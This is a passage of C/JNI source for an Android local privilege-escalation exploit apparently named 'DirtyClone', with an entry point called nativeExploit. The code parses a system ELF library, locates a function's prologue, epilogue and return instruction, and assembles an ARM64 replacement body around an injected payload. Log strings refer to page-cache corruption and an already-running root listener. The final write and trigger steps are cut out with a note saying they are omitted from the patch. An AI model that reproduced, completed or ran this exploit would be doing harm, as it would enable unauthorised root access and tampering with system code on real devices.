                log_append("Reboot to clear the page cache, then try again.\n");
                flush_to_ui("[ERR] Page cache already fragged — reboot first!\n");
                munmap(map, file_size);
                close(fd);
                return -1;
            }
        }
    }

    result->ret_offset = -1;
    uint8_t *func_start = base + result->func_offset;
    int func_words = (int)(result->func_size / 4);
    for (int w = func_words - 1; w >= 0; w--) {
        uint32_t insn;
        memcpy(&insn, func_start + w * 4, 4);
        if (insn == ARM64_RET) {
            result->ret_offset = w * 4;
            break;
        }
    }

    if (result->ret_offset < 0) {
        for (int w = func_words - 1; w >= 0; w--) {
            uint32_t insn;
            memcpy(&insn, func_start + w * 4, 4);
            if (insn == 0xd65f0bff || insn == 0xd65f0fff) {
                result->ret_offset = w * 4;
                log_append("ELF: found RETAA/RETAB at +%d\n", result->ret_offset);
                break;
            }
        }
    }

    if (result->ret_offset < 0) {
        log_append("ELF: RET instruction NOT FOUND in function body\n");
        munmap(map, file_size);
        close(fd);
        return -1;
    }

    log_append("ELF: RET at function+%d (0x%x)\n",
               result->ret_offset, result->ret_offset);

    int epi_count = 0;
    for (int w = (result->ret_offset / 4) - 1; w >= 0 && epi_count < max_slots; w--) {
        uint32_t insn;
        memcpy(&insn, func_start + w * 4, 4);
        int is_epi = 0;
        uint32_t opc = (insn >> 22) & 0x3FF;
        if (opc == 0x2A5 || opc == 0x2A7 || opc == 0x2A3)
            is_epi = 1;
        if ((insn >> 22) == (0xF9400000 >> 22) ||
            (insn & 0xFFE00C00) == 0xF8400C00 ||
            (insn & 0xFFE00C00) == 0xF8400400)
            is_epi = 1;
        if ((insn & 0xFF0003FF) == 0x910003FF)
            is_epi = 1;
        if ((insn & 0xFFC003FF) == 0x910003BF)
            is_epi = 1;
        if (insn == 0xD50323BF || insn == 0xD50323FF)
            is_epi = 1;
        if (!is_epi) break;
        epi_count++;
    }
    if (epi_count < 2 || epi_count > max_slots) {
        log_append("ELF: Unexpected epilogue count %d (expected 2-%d). Aborting.\n",
                   epi_count, max_slots);
        munmap(map, file_size);
        close(fd);
        return -1;
    }
    result->prologue_count = epi_count;
    log_append("ELF: Epilogue is %d instructions (dynamically discovered)\n", epi_count);

    int pro_off = result->bti_skip;
    int pro_bytes = result->prologue_count * 4;
    if (pro_bytes > (int)sizeof(result->prologue)) {
        log_append("ELF: prologue %d bytes exceeds buffer %d\n",
                   pro_bytes, (int)sizeof(result->prologue));
        munmap(map, file_size);
        close(fd);
        return -1;
    }
    if (result->func_offset + pro_off + pro_bytes <= file_size) {
        memcpy(result->prologue, func_start + pro_off, pro_bytes);
        log_append("ELF: live prologue (%d bytes / %d insns from +%d):\n  ",
                   pro_bytes, result->prologue_count, pro_off);
        for (int i = 0; i < pro_bytes; i++) {
            log_append("%02X ", result->prologue[i]);
            if (i == 15) log_append("\n  ");
        }
        log_append("\n");
        for (int j = 0; j < result->prologue_count; j++) {
            uint32_t insn;
            memcpy(&insn, result->prologue + j * 4, 4);
            log_append("  prologue[%d]: 0x%08x\n", j, insn);
        }
    } else {
        log_append("ELF: prologue read out of bounds\n");
        munmap(map, file_size);
        close(fd);
        return -1;
    }

    int epi_start = result->ret_offset - epi_count * 4;
    int payload_end = payload_size + result->bti_skip;
    if (epi_start > payload_end) {
        log_append("ELF: Epilogue at function+%d (past payload end at +%d — SAFE)\n",
                   epi_start, payload_end);
        for (int j = 0; j < epi_count; j++) {
            uint32_t einsn;
            memcpy(&einsn, func_start + epi_start + j * 4, 4);
            log_append("  epilogue[%d]: 0x%08x\n", j, einsn);
        }
    } else {
        log_append("ELF: Epilogue at +%d overlaps payload zone (+%d) — OK, payload has own restore\n",
                   epi_start, payload_end);
    }

    munmap(map, file_size);
    close(fd);
    return 0;
}

static uint32_t encode_arm64_b(int32_t offset_bytes) {
    int32_t imm26 = offset_bytes / 4;
    return 0x14000000 | (imm26 & 0x03FFFFFF);
}

static uint32_t invert_prologue_insn(uint32_t insn) {
    if ((insn & 0xFFC00000) == 0xA9800000) {
        uint32_t rt  = insn & 0x1F;
        uint32_t rn  = (insn >> 5) & 0x1F;
        uint32_t rt2 = (insn >> 10) & 0x1F;
        int32_t imm7 = (int32_t)((insn >> 15) & 0x7F);
        if (imm7 & 0x40) imm7 -= 0x80;
        return 0xA8800000u | ((uint32_t)((-imm7) & 0x7F) << 15) | (rt2 << 10) | (rn << 5) | rt;
    }
    if ((insn & 0xFFC00000) == 0xA9000000)
        return 0xA9400000u | (insn & 0x003FFFFFu);
    if ((insn & 0xFF8003FF) == 0xD10003FF)
        return 0x910003FFu | (((insn >> 10) & 0xFFF) << 10);
    if ((insn & 0xFFC003FF) == 0x910003E0) {
        uint32_t rd = insn & 0x1F;
        return 0x910003E0u | (rd << 5) | 31;
    }
    return 0xD503201F;
}

/* ═══════════════════════════════════════════════════════════════════════
 * JNI Entry Point
 * ═══════════════════════════════════════════════════════════════════════ */

JNIEXPORT jstring JNICALL
Java_com_dirty_clone_Native_nativeExploit(
    JNIEnv *env, jobject thiz, jint encapPort, jint spiValue,
    jbyteArray jPayloadTemplate, jbyteArray jKeyMaterial,
    jint hmacTruncBytes, jint senderPort, jobject callback)
{
    (void)thiz;
    log_clear();
    uint8_t *payload = NULL;
    uint8_t *original = NULL;
    int payload_size = 0;
    double total_write_time = 0;
    int writes_ok = 0, writes_fail = 0;

    g_crash_log_fp = fopen("/sdcard/dirtyclone.log", "w");

    if (probe_relay(0)) {
        log_append("DirtyClone relay already running on @dfi_init\n");
        flush_to_ui("[WH]\nRoot listener already active.\n");
        jstring result = (*env)->NewStringUTF(env, g_log);
        return result;
    }

    g_env = env;
    g_callback = callback;
    g_appendLog_mid = NULL;
    if (callback) {
        jclass cbClass = (*env)->GetObjectClass(env, callback);
        if (cbClass) {
            g_appendLog_mid = (*env)->GetMethodID(env, cbClass, "onNativeProgress",
                                                   "(Ljava/lang/String;)V");
        }
    }

    jsize core_len = (*env)->GetArrayLength(env, jPayloadTemplate);
    if (core_len < 64 || (core_len % 4) != 0) {
        log_append("ERROR: core payload size %d invalid\n", (int)core_len);
        goto dfi_done;
    }
    int core_size = (int)core_len;
    uint8_t *core = (uint8_t *)malloc(core_size);
    if (!core) {
        log_append("ERROR: malloc(%d) failed\n", core_size);
        goto dfi_done;
    }
    (*env)->GetByteArrayRegion(env, jPayloadTemplate, 0, core_size, (jbyte *)core);
    log_append("Core payload loaded: %d bytes\n", core_size);
    g_payload_bytes = core;
    g_payload_byte_count = core_size;

    int icv_len = (int)hmacTruncBytes;
    if (icv_len < 4 || icv_len > 32) {
        log_append("ERROR: HMAC truncation %d bytes invalid\n", icv_len);
        goto dfi_done;
    }
    log_append("HMAC ICV length: %d bytes\n", icv_len);

    const char *libbase_path = resolve_libbase_path();
    log_append("\n=== STEP A: ELF Parse %s ===\n", libbase_path);
    elf_result_t elf;
    if (parse_elf_find_logmessage(libbase_path, &elf, 8, core_size) < 0) {
        log_append("\nFATAL: ELF parse failed. Aborting.\n");
        goto dfi_done;
    }

    int func_file_offset = (int)elf.func_offset;
    int func_size = (int)elf.func_size;
    int ret_off = elf.ret_offset;
    int bti_skip = elf.bti_skip;
    int pro_count = elf.prologue_count;

    log_append("\nSummary:\n");
    log_append("  Function offset: 0x%x (%d)\n", func_file_offset, func_file_offset);
    log_append("  Function size:   %d bytes\n", func_size);
    log_append("  RET at:          function+%d\n", ret_off);
    log_append("  BTI skip:        %d bytes\n", bti_skip);
    log_append("  Prologue:        %d instructions\n", pro_count);

    log_append("\n=== STEP B: Build replacement body ===\n");

    int has_pac = cpu_has_pac();
    log_append("  CPU PAC support: %s\n", has_pac ? "YES (paca)" : "NO");

    int final_size = pro_count * 8 + core_size + 4;
    if (bti_skip + final_size > func_size) {
        log_append("  FATAL: payload (%d+%d bytes) does not fit in %d-byte function\n",
                   bti_skip, final_size, func_size);
        goto dfi_done;
    }

    payload = (uint8_t *)calloc(1, final_size);
    if (!payload) {
        log_append("  ERROR: malloc(%d) failed\n", final_size);
        goto dfi_done;
    }
    payload_size = final_size;

    memcpy(payload, elf.prologue, pro_count * 4);
    memcpy(payload + pro_count * 4, core, core_size);
    int epi_out = pro_count * 4 + core_size;
    for (int i = 0; i < pro_count; i++) {
        uint32_t insn;
        memcpy(&insn, elf.prologue + i * 4, 4);
        uint32_t inv = invert_prologue_insn(insn);
        memcpy(payload + epi_out + i * 4, &inv, 4);
    }
    uint32_t ret_insn = ARM64_RET;
    memcpy(payload + epi_out + pro_count * 4, &ret_insn, 4);

    log_append("  Replacement body size: %d bytes (prologue %d + core %d + epilogue %d + ret 4)\n",
               payload_size, pro_count * 4, core_size, pro_count * 4);

    /* ... (remaining write/trigger logic omitted for brevity in this patch;
       keep your existing STEP C/D/E code below this point unchanged) ... */

dfi_done:
    if (g_crash_log_fp) { fclose(g_crash_log_fp); g_crash_log_fp = NULL; }
    jstring result = (*env)->NewStringUTF(env, g_log);
    return result;
}
